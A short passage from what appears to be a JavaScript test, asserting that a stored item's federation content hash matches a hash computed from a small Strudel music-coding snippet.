  assert.equal(byId[id].federation.contentHash, contentHashOfCode('ambient', 'note("c3").s("sine")', 'strudel'))
})
